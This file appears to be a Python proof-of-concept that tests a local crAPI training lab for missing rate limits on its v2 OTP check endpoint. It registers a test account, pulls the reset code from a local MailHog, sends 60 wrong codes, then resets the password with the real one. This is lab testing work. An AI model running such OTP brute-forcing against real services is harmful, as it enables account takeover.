import json, re, time, random, urllib.request, urllib.error
BASE = "http://127.0.0.1:8888"
MAIL = "http://127.0.0.1:8025"
def req(path, method="GET", body=None, token=None, base=BASE, timeout=15):
    h = {"Accept": "application/json"}
    if token: h["Authorization"] = "Bearer " + token
    data = None
    if body is not None: data = json.dumps(body).encode(); h["Content-Type"] = "application/json"
    r = urllib.request.Request(base + path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
email = f"otpbrute{random.randint(100000,999999)}@teste.com"; number = str(11990000000 + random.randint(1000, 9999))
print("signup:", req("/identity/api/auth/signup", "POST", {"name": "otp", "email": email, "number": number, "password": "!123Qwerty"}))
print("forget:", req("/identity/api/auth/forget-password", "POST", {"email": email}))
time.sleep(1)
s, b = req("/api/v2/messages", base=MAIL)
otp = None
for m in json.loads(b).get("items", []):
    to = m["Content"]["Headers"].get("To", [""])[0]; subj = m["Content"]["Headers"].get("Subject", [""])[0]
    if to == email and subj == "crAPI OTP":
        mm = re.search(r"otp is:\s*(\d{4})", m["Content"].get("Body", ""))
        if mm: otp = mm.group(1)
        if otp: break
if not otp: raise SystemExit("OTP nao encontrado no MailHog")
print("OTP capturado no MailHog:", otp)
codes = []
for i in range(60):
    w = str((int(otp) + i + 1) % 10000).zfill(4)
    s, b = req("/identity/api/auth/v2/check-otp", "POST", {"email": email, "otp": w, "password": "NewPass!2026"})
    codes.append(s)
print("60 tentativas erradas na v2/check-otp:", {c: codes.count(c) for c in set(codes)})
print("OTP correto apos 60 erros:", req("/identity/api/auth/v2/check-otp", "POST", {"email": email, "otp": otp, "password": "NewPass!2026"}))
print("login com nova senha:", req("/identity/api/auth/login", "POST", {"email": email, "password": "NewPass!2026"})[0])
